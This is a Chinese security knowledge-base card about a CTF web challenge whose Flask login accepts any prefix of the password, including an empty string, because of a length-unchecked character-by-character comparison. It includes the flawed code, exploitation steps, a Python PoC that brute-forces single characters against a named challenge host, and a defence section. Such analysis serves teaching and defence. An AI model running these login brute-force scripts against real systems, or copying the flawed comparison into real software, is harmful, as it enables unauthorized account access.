---
id: web-generic-auth-password-prefix-length-unchecked
title: 密码逐字符比较缺长度校验：任意前缀（甚至空串/单字符命中首字符）即通过登录
type: scenario
domain: web
path: web/generic/auth
technique: password-prefix-comparison-length-unchecked
tags:
- python
- flask
- authentication
- logic-flaw
- prefix
- length-check
- password
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1028
  verified_at: '2026-12-10T06:28:49+08:00'
  notes: 已对照原文与图 11-13 核对：compare_password 遍历输入长度、失配即 False、循环结束默认 True，任意前缀/空串通过；原文附单字符 fuzz 脚本与本地复现截图，机制一致。注：卡内“本案密码首字符为 g”为据本地演示截图推断，原文正文未显式给出远端密码首字符，不影响前缀绕过结论；未对原题复现。
url: /docs/web/generic/auth/web-generic-auth-password-prefix-length-unchecked/
draft: false
kb_aliases:
- 密码前缀绕过
- 逐字符比较缺长度校验
- compare_password 返回 True
- 空密码绕过
- 首字符即登录
- 前缀匹配认证缺陷
---

## 一句话结论

登录校验写成"遍历用户输入逐字符与正确密码比较，遇到不同立即返回 False，循环正常结束就返回 True"，却没有先校验长度：任何**正确密码的前缀**都会被判为正确，单字符输入只要等于密码首字符即可登录拿到 flag；推而广之，空字符串会让循环一次都不执行、直接返回 True。

## 原理

- 代码逻辑：
  ```python
  def compare_password(input_password):
      for i, char in enumerate(input_password):
          if char != correct_password[i]:
              return False
      return True
  ```
  循环只遍历**用户输入**的长度。输入是正确密码的前缀时，每个字符都能对上，循环结束落到 `return True`；输入为空串时循环体不执行，同样返回 True。
- 正确写法应同时比较长度（或直接 `hmac.compare_digest(input, correct)`）：认证谓词是"输入与密码完全相等"，而不是"输入的每个字符是密码对应位置的前缀"。
- 本案登录接口把该布尔值直接作为是否登录成功的依据，成功分支回显 flag；错误分支回显 GPT-2 生成的安慰消息，便于用响应差异判定命中。
- 攻击面：单字符字典最多 94 次请求即可命中密码首字符（本案密码首字符为 `g`，命中后返回 `flag{...}`）；若服务允许空密码提交，则一次请求即可登录。
- **为什么成立**：短输入不会触碰密码的后续字符，逐字符循环"没遇到不匹配"被误当成"全部匹配"；实现者把"循环内未返回 False"当作相等，忽略了长度维度。同类的 `startswith`/`strncmp(input, correct, len(input))`/`in` 判断也各有相同缺陷。

## 触发条件

- 登录/校验代码手写逐字符比较，循环上界是用户输入长度，循环后默认返回成功。
- 接口允许提交任意长度（含空串、单字符）的密码。
- 响应可区分成功/失败（flag 回显、页面差异、状态码或长度）。

## 利用步骤

1. 审计/黑盒识别逐字符比较逻辑：错误响应中可能出现比较位置索引、耗时随前缀长度变化等特征。
2. 用单字符字典（字母/数字/符号）逐一向 `/login` 提交 `password=<单字符>`，检查响应是否出现成功标志（如 `flag{`）。
3. 命中首字符即登录成功；如需继续（例如服务要求后续字符），再逐位扩展前缀（`正确前缀 + 新字符`）。
4. 同时尝试空密码 `password=`：若服务端接受空值，`compare_password("")` 直接返回 True，一步登录。

## PoC

```python
import requests, string

url = "https://moving-slowly.cybr.club/login"
for ch in string.printable:
    r = requests.post(url, data={"password": ch})
    if "flag{" in r.text:          # 成功标志
        print("prefix hit:", repr(ch))
        print(r.text)
        break
```

```python
# 本地逻辑复现
correct_password = "test"
def compare_password(input_password):
    for i, char in enumerate(input_password):
        if char != correct_password[i]:
            return False
    return True
assert compare_password("t") is True    # 单字符命中首字符
assert compare_password("") is True     # 空串：循环不执行
assert compare_password("tes") is True  # 任意前缀
```

## 变体与关联

- 谓词变体：`correct.startswith(input)`、`strncmp(input, correct, strlen(input)) == 0`、`input in correct`、只校验哈希前缀/token 前缀的 API 鉴权。
- 利用方式变体：单字符枚举首字符（本案，非预期解）；预期解是逐字符比较短路造成的时延侧信道，见 [[web-generic-auth-per-char-sleep-timing-password-oracle]]（本卡差异：无需测时，逻辑本身直接接受前缀）。
- 关联：比较函数类型混淆/弱类型（`==` vs `===`、魔法哈希）属另一类，见 [[web-generic-auth-per-char-sleep-timing-password-oracle]] 同目录卡。
- 局限：若服务端在比较前强制长度等于密码长度，或空输入被框架拒绝，则前缀绕过不成立。

## 检测与防御

- 检测：登录接口出现大量单字符/空前缀请求且命中成功；错误响应随输入长度/位置变化；同一账号高频尝试。
- 防御：使用语言内置的常量时间比较并显式比较长度（Python `hmac.compare_digest`、PHP `hash_equals`）；禁止空密码；比较失败时统一响应与耗时；登录失败计数与限速。
